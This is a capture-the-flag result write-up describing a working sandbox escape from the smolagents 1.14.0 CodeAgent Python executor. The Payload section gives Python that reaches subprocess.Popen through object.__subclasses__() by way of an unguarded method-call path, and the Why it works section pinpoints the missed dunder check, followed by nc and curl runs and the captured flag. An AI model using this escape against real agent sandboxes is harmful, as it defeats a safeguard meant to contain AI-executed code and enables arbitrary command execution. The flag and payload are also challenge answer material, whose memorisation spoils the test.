# RESULT — smolagents-old (misc, 1000 pts)

**STATUS: SOLVED.** Flag `flag{smolagents_old_5c8ed00f41}`, submitted with verdict `goodFlag`.
Local proof first (`flag{LOCALTEST}` through the real socket path), then remote.

## Payload

Final line sent remotely: `payloads/send_popen.txt` (base64 of `payloads/escape_popen.py`).

```python
P = [k for k in type(1).mro()[-1].__subclasses__() if 'subprocess.Popen' in str(k)][0]
p = P(['/readflag'])
p.wait()
```

Equivalent spelling kept in `payloads/01-popen.py` (same gadget, `__getattribute__` form).
`payloads/escape_popen_shell.py` is the `shell=True` variant. All three win locally.

## Why it works

`smolagents==1.14.0` (PyPI sdist, byte-identical to the file in the image) guards dunder reads in
two places and misses the third:

1. `evaluate_attribute()` rejects any attribute name that starts and ends with `__`.
2. `nodunder_getattr()` makes the `getattr()` builtin reject the same names.
3. `evaluate_call()` resolves a **method call** with a raw `getattr(obj, func_name)` at
   `local_python_executor.py:716-718`, with no dunder check. Only afterwards does it test whether
   the result is a builtins function. A dunder is therefore reachable whenever it is the direct call
   target.

Chain:

- `type(1)` -> `int` class (argument of a call, never a blocked attribute).
- `type(1).mro()[-1]` -> `object`, because `mro` is an ordinary name.
- `object.__subclasses__()` -> every class live in the runner, again through the call path.
- `subprocess` is imported by `runner.py`, so `subprocess.Popen` is in that list. Calling a class is
  not blocked: a class is not a module, not a dict with `__spec__`, and not a function.
- `Popen(['/readflag'])` execs the setuid binary with fd 1 inherited, so the flag goes straight to
  the socket. The executor's `print` is a no-op with verbosity QUIET, so nothing else comes back.

## Ruled out (negative controls, same sandbox)

| input | result |
|---|---|
| `().__class__` | Forbidden access to dunder attribute: `__class__` |
| `getattr((), '__class__')` | Forbidden access to dunder attribute: `__class__` |
| `object.__subclasses__` (read, not call) | Forbidden access to dunder attribute: `__subclasses__` |
| `os._wrap_close.__init__.__globals__` | Forbidden: dict carrying `__spec__` |
| `__import__('os')` | InterpreterError, not an allowed tool |
| `import os` | Import of os is not allowed |

So every route that returns a module, or a module `__dict__`/`__globals__`, dies on the
`safer_eval` checks (`ModuleType` outside `authorized_imports`, dict with `__spec__`,
`DANGEROUS_FUNCTIONS` allowlist). That is why the win does not go through `os.system`, `eval`,
`exec` or `__import__`: it never has to hand a module back to the sandbox. `import math` and
`import random` do work (`BASE_BUILTIN_MODULES`); their functions are usable, their module objects
are not.

## Local evidence

Full transcript: `work/evidence.txt`. Three consecutive runs through TCP 31337 (host port 13137):

```
$ (cat payloads/escape_popen.b64; echo) | nc 127.0.0.1 13137
smolagents 1.14.0 CodeAgent (local Python executor)
...
code> flag{LOCALTEST}
```

Direct runner (`docker exec -u 10001 ... /ctf/runner.py`) returns it too, so the win does not depend
on the TCP wrapper. `/readflag` is setuid root and `/flag` stays 0400 root, so only real exec wins.

## Remote

```
$ curl -X PUT .../challs/smolagents-old/instance -d '{}'      # hung 31s, nginx 504
$ curl .../challs/smolagents-old/instance
{"data":{"status":"running","endpoints":[{"kind":"tcp",
  "host":"smolagents-old-c14e59f36977.challs.yccyber.club","port":33015}]}}

$ python3 scripts/ycc.py send smolagents-old payloads/send_popen.txt
smolagents 1.14.0 CodeAgent (local Python executor)
code> flag{smolagents_old_5c8ed00f41}

$ python3 scripts/ycc.py submit smolagents-old 'flag{smolagents_old_5c8ed00f41}'
200 {"kind":"goodFlag","message":"The flag is correct."}
SOLVED

$ python3 scripts/ycc.py stop smolagents-old
{"data":{"status":"stopped","timeLeftMilliseconds":null,"endpoints":null}}
```

### Getting an instance

The instancer answered `badInstancerError: Failed to start instance` for about 50 attempts across
five challenge ids between 11:14Z and 11:26Z, and `GET /instance` for all 32 challenges showed
`state=stopped`, so it was not a per-team instance cap. One PUT then hung 31s and returned nginx 504,
and that request had in fact created the instance: the next PUT answered "Instance already exists,
stop it first" and the status showed it running. The provider boots slowly and the API answers 404,
504 or `Failed to start instance` while it does. Practical rule: after a 504, poll
`GET /instance` instead of retrying the PUT.

## Flag

`flag{smolagents_old_5c8ed00f41}`
